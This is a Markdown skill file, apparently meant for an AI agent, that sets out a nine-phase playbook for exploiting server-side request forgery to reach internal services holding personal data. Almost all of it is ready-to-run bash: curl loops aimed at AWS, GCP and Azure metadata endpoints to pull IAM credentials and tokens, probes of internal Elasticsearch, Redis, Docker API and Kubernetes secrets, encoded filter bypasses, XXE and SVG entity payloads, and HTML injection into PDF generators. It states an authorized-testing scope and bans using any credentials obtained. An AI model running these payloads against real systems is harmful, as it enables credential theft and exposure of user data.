---
name: ssrf-pii
description: "Invoke this skill when the target accepts user-supplied URLs (profile picture URL, import URL, webhook, PDF generator, link preview, XML/SSRF via DTD) and the task is using Server-Side Request Forgery to reach internal services that return user PII: cloud instance metadata (AWS/GCP/Azure IAM credentials), internal Elasticsearch or MongoDB APIs, internal admin panels with user data, Redis session stores, Kubernetes service account tokens, and internal microservice user APIs that are reachable only from the server itself. Bug bounty and authorized engagement use only."
---

# SSRF for Internal PII Access

Under an **authorized** engagement, exploit SSRF vulnerabilities to reach internal infrastructure that holds user PII — cloud metadata (yielding IAM credentials), internal databases, internal user APIs, and session stores that the public internet cannot reach. SSRF is especially powerful because internal services often have no authentication, assuming network-layer protection. Prove with the minimum confirming response — do not use any obtained cloud credentials to access data stores.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Fetching cloud metadata endpoint to prove credential access is possible | Using obtained IAM credentials to actually access S3 buckets or databases |
| Reaching an internal Elasticsearch to prove it is accessible | Querying internal services for real user data beyond one sample record |
| Demonstrating the SSRF chain proves internal access | Pivoting from SSRF to pivot further into the internal network |

## Phase 1: Identify SSRF injection points

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# Start interactsh-client first
interactsh-client -server oast.pro &

# Common SSRF injection points — URL parameters accepted by server
SSRF_PARAMS=(
    # Profile/avatar
    "url=" "image_url=" "avatar_url=" "photo_url=" "picture_url="
    # Import/fetch
    "import_url=" "fetch_url=" "file_url=" "source_url=" "feed_url=" "rss_url="
    # Integrations/webhooks
    "callback_url=" "webhook_url=" "notify_url=" "hook_url=" "redirect_url="
    # PDF/screenshot generators
    "page_url=" "render_url=" "print_url=" "pdf_url=" "screenshot_url="
    # Link previews
    "preview_url=" "embed_url=" "og_url=" "link=" "uri="
    # XML/SOAP
    "xml_url=" "wsdl=" "dtd_url="
)

# Test each parameter with collaborator URL
for param in "${SSRF_PARAMS[@]}"; do
    echo "Testing: ${param}${COLLAB_URL}/test"
    curl -s -X POST "${TARGET}/api/import" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "${param}${COLLAB_URL}/ssrf-test-$(date +%s)" \
        --max-time 10 > /dev/null
done

echo "Check interactsh output for DNS/HTTP callbacks"

# Also search JS bundles for fetch/axios calls to user-controlled URLs
curl -s "${TARGET}/" | grep -oP '"[^"]+\.js"' | tr -d '"' | while read js; do
    curl -s "${TARGET}/${js}" | grep -iE "fetch\(|axios\.get\(|request\(url|loadURL|renderURL" | grep -v "localhost\|127\." | head -3
done
```

## Phase 2: AWS instance metadata (IMDSv1 — most common)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# IMDSv1 is accessible without token at 169.254.169.254
# Try multiple input fields and encodings

SSRF_ENDPOINT="${TARGET}/api/fetch"  # or profile picture URL, import URL, etc.

# Direct request to metadata
for target_url in \
    "http://169.254.169.254/latest/meta-data/" \
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
    "http://169.254.169.254/latest/user-data" \
    "http://169.254.169.254/latest/meta-data/hostname" \
    "http://169.254.169.254/latest/meta-data/ami-id"; do
    
    echo "=== Testing: $target_url ==="
    curl -s -X POST "${SSRF_ENDPOINT}" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"${target_url}\"}" | head -20
done

# If IAM role name is returned, fetch its credentials:
ROLE_NAME="<role-name-from-above>"
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"url\": \"http://169.254.169.254/latest/meta-data/iam/security-credentials/${ROLE_NAME}\"}" \
    | jq '{AccessKeyId, SecretAccessKey: ("***" + (.SecretAccessKey // "" | .[-4:])), Token: "REDACTED"}'
# Record ONLY that credentials exist — do NOT use them
```

## Phase 3: GCP / Azure metadata

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
SSRF_ENDPOINT="${TARGET}/api/fetch"

# GCP metadata (requires Metadata-Flavor: Google header — only works in some SSRF contexts)
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://metadata.google.internal/computeMetadata/v1/?recursive=true", "headers": {"Metadata-Flavor": "Google"}}' | jq .

# GCP alternative endpoint
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "headers": {"Metadata-Flavor": "Google"}}' | jq .

# Azure IMDS (requires Metadata: true header)
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "headers": {"Metadata": "true"}}' | jq .

# Azure identity endpoint
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", "headers": {"Metadata": "true"}}' | jq .
```

## Phase 4: Internal services via SSRF

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
SSRF_ENDPOINT="${TARGET}/api/fetch"

# Scan internal services that may hold user PII
INTERNAL_TARGETS=(
    "http://localhost:9200/"                      # Elasticsearch
    "http://127.0.0.1:9200/_cat/indices?v"        # ES indices
    "http://localhost:27017/"                      # MongoDB HTTP (old)
    "http://127.0.0.1:6379/"                       # Redis
    "http://localhost:8080/admin/users"            # Internal admin
    "http://127.0.0.1:8080/api/internal/users"    # Internal API
    "http://internal-api:8080/users"              # Docker service name
    "http://user-service:3000/users"              # Microservice
    "http://auth-service:8080/users"              # Auth service
    "http://localhost:5601/"                       # Kibana
    "http://127.0.0.1:4040/api/tunnels"           # ngrok
    "http://localhost:2375/containers/json"        # Docker API
    "http://10.0.0.1:9200/"                       # VPC internal ES
    "http://172.17.0.1:9200/"                     # Docker bridge
    "http://kubernetes.default.svc/api/v1/namespaces/default/secrets"  # K8s
)

for internal_url in "${INTERNAL_TARGETS[@]}"; do
    echo "=== Testing internal: $internal_url ==="
    response=$(curl -s -X POST "${SSRF_ENDPOINT}" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"${internal_url}\"}" --max-time 5)
    
    if [ -n "$response" ] && [ "$response" != "null" ]; then
        echo "$response" | head -5
    fi
done
```

## Phase 5: SSRF via URL bypass filters

If the target has a URL allowlist or blocklist, try these bypasses:

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
SSRF_ENDPOINT="${TARGET}/api/fetch"

# 169.254.169.254 bypass attempts
BYPASS_URLS=(
    # Decimal encoding
    "http://2852039166/"           # 169.254.169.254 as decimal
    "http://0xa9fea9fe/"           # Hex
    # IPv6
    "http://[::ffff:169.254.169.254]/"
    "http://[0:0:0:0:0:ffff:169.254.169.254]/"
    # URL tricks
    "http://169.254.169.254.nip.io/"
    "http://169.254.169.254@example.com/"
    # DNS rebinding (use external service)
    "http://make-169-254-169-254.1.1.1.1.xip.io/"
    # Protocol alternatives
    "dict://169.254.169.254:80/INFO"
    "gopher://169.254.169.254:80/_GET%20/latest/meta-data/"
    # Case variation
    "http://169.254.169.254/LATEST/meta-data/"
    # Double encoding
    "http://169%2e254%2e169%2e254/"
    # Mixed encoding
    "http://169.0xFE.169.0xFE/"
)

for bypass_url in "${BYPASS_URLS[@]}"; do
    echo "Bypass: $bypass_url"
    curl -s -X POST "${SSRF_ENDPOINT}" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"${bypass_url}\"}" --max-time 5 | head -3
done
```

## Phase 6: XXE-based SSRF (XML input)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# Find XML parsing endpoints
XML_ENDPOINTS=(
    "/api/import/xml"
    "/api/upload"
    "/api/data/import"
    "/api/svg/upload"
    "/api/xmlrpc"
    "/xmlrpc.php"
)

# XXE SSRF payload
XXE_PAYLOAD='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>'

for endpoint in "${XML_ENDPOINTS[@]}"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${TARGET}${endpoint}" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/xml" \
        -d "$XXE_PAYLOAD")
    [ "$status" != "404" ] && echo "XML endpoint ${endpoint}: HTTP $status"
done

# SVG-based SSRF (SVG files are parsed as XML)
cat > /tmp/xxe.svg << 'SVGEOF'
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<svg xmlns="http://www.w3.org/2000/svg">
<text y="20">&xxe;</text>
</svg>
SVGEOF

# Try uploading SVG
curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/xxe.svg;type=image/svg+xml" | jq .
```

## Phase 7: SSRF via PDF generator (common in reports/invoices)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# Apps that generate PDFs of user pages often use headless browsers
# The browser renders the HTML including <script> and <iframe> tags server-side

# If there's a "export as PDF" or "print invoice" function:
# Inject an img/iframe/script tag that points to collaborator
# The PDF generator server fetches the resource → SSRF

# Step 1: Find an editable text field that gets rendered in the PDF
# (name, bio, description, company name, invoice notes, etc.)

# Step 2: Inject an SSRF payload in the editable field
PAYLOAD_FIELD="<img src=\"http://169.254.169.254/latest/meta-data/\">"

curl -s -X PUT "${TARGET}/api/user/profile" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"bio\": \"${PAYLOAD_FIELD}\"}" | jq .

# Step 3: Trigger PDF generation
curl -s -X POST "${TARGET}/api/invoice/generate" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"download": true}' --output /tmp/ssrf_invoice.pdf

# If the PDF contains the response from metadata endpoint: SSRF confirmed
strings /tmp/ssrf_invoice.pdf | grep -iE "ami-|ec2|instance-id|iam"
```

## Phase 8: DNS rebinding to bypass SSRF filters

If the target validates the URL before fetching (and the IP is not 169.254.x):

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
SSRF_ENDPOINT="${TARGET}/api/fetch"

# Use a DNS rebinding service:
# 1. First DNS lookup returns a valid public IP (passes validation)
# 2. Second DNS lookup (actual fetch) returns 169.254.169.254
# Services: rebind.network, nip.io, etc.

# Or test with 0.0.0.0 (binds to all interfaces)
curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://0.0.0.0:9200/"}' | jq .

curl -s -X POST "${SSRF_ENDPOINT}" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"url": "http://0.0.0.0:6379/"}' | jq .
```

## Phase 9: gau — find historical endpoints that may expose SSRF injection points

```bash
TARGET_DOMAIN="target.example.com"
SESSION="<your-session-cookie>"

# gau fetches URLs from Wayback Machine, Common Crawl, AlienVault OTX
# Historical URLs often include debug/legacy endpoints still alive on the server

gau "$TARGET_DOMAIN" --threads 5 --timeout 15 2>/dev/null \
    | grep -iE "url=|image_url=|fetch=|import_url=|load=|redirect=|callback=|webhook=|notify_url=|page=|source=" \
    | sort -u \
    | head -30

# Save all URLs for broader analysis
gau "$TARGET_DOMAIN" --threads 5 2>/dev/null | sort -u > /tmp/gau_urls.txt
echo "Total historical URLs: $(wc -l < /tmp/gau_urls.txt)"

# Filter for URL-accepting parameters (prime SSRF candidates)
grep -iP "[?&](url|image_url|fetch|import|load|redirect|callback|webhook|notify_url|page_url|pdf_url|source|uri|link|href|src)=" \
    /tmp/gau_urls.txt | sort -u

# Test each SSRF candidate with collaborator URL
COLLAB_URL="https://<your-id>.oast.pro"
grep -iP "[?&](url|image_url|fetch|import)=" /tmp/gau_urls.txt | sort -u | while read gau_url; do
    # Replace parameter value with collaborator URL
    ssrf_test=$(echo "$gau_url" | sed -E 's/(url|image_url|fetch|import)=[^&]*/\1='"${COLLAB_URL}"'/gI')
    curl -s "$ssrf_test" -H "Cookie: session=${SESSION}" -o /dev/null --max-time 5
done
echo "Sent SSRF probes — check interactsh-client for DNS/HTTP callbacks"
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| interactsh-client | OOB DNS/HTTP callback to confirm blind SSRF | Available after rebuild |
| gau | Fetch historical URLs to find SSRF injection points | Available after rebuild |
| curl | SSRF payload delivery, bypass testing | Always available |
| nuclei | SSRF templates (`nuclei -t vulnerabilities/ssrf/`) | Available in image |
| dnsx | DNS resolution for bypass validation | Available after rebuild |

## Completion self-check

- [ ] All URL-accepting parameters and endpoints were identified.
- [ ] Collaborator (interactsh) was used to confirm SSRF via OOB DNS/HTTP.
- [ ] AWS/GCP/Azure instance metadata endpoints were tested.
- [ ] Internal service addresses (localhost, 127.0.0.1, 10.x, 172.x) were probed.
- [ ] Common SSRF filter bypasses (decimal, hex, IPv6, encoding) were attempted.
- [ ] XML input endpoints were tested for XXE-based SSRF.
- [ ] PDF/report generators were tested for HTML injection leading to SSRF.
- [ ] Evidence shows SSRF is confirmed and what internal resource is reachable (not the data itself).
